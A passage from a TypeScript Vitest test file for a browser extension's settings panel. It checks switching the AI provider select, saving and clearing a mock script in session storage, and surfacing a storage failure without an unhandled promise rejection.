        getByTestId(container, 'provider-select') as HTMLSelectElement,
        'mock',
      );
      await vi.waitFor(() => {
        expect(getByTestId(container, 'mock-script-helper')).toBeTruthy();
      });
      // Switching off ollama unmounted OllamaOriginHelper and cleared its copy timer
      expect(clearTimeoutSpy).toHaveBeenCalled();

      const customMock = {
        turns: [{ text: 'Saved directly', finishReason: 'stop' }],
      };
      setInputValue(
        getByTestId(container, 'mock-script-input') as HTMLTextAreaElement,
        JSON.stringify(customMock),
      );
      clickEl(getByTestId(container, 'save-mock-script-btn'));
      await vi.waitFor(async () => {
        const storedSession = await fakeBrowser.storage.session.get(
          MOCK_SCRIPT_SESSION_KEY,
        );
        expect(storedSession[MOCK_SCRIPT_SESSION_KEY]).toEqual(customMock);
      });

      setInputValue(
        getByTestId(container, 'mock-script-input') as HTMLTextAreaElement,
        '',
      );
      clickEl(getByTestId(container, 'save-mock-script-btn'));
      await vi.waitFor(async () => {
        const storedSession = await fakeBrowser.storage.session.get(
          MOCK_SCRIPT_SESSION_KEY,
        );
        expect(storedSession[MOCK_SCRIPT_SESSION_KEY]).toBeUndefined();
      });

      // 7. handleProviderChange catches storage rejection without unhandledRejection
      vi.spyOn(fakeBrowser.storage.local, 'set').mockRejectedValueOnce(
        new Error('Provider switch storage failure'),
      );
      setSelectValue(
        getByTestId(container, 'provider-select') as HTMLSelectElement,
        'anthropic',
      );
      await vi.waitFor(() => {
        expect(
          getByTestId(container, 'settings-feedback').textContent,
        ).toContain('Provider switch storage failure');
      });

      await new Promise((r) => setTimeout(r, 20));
      expect(unhandled).toHaveLength(0);
    } finally {
      process.off('unhandledRejection', onUnhandled);
    }
  });
});
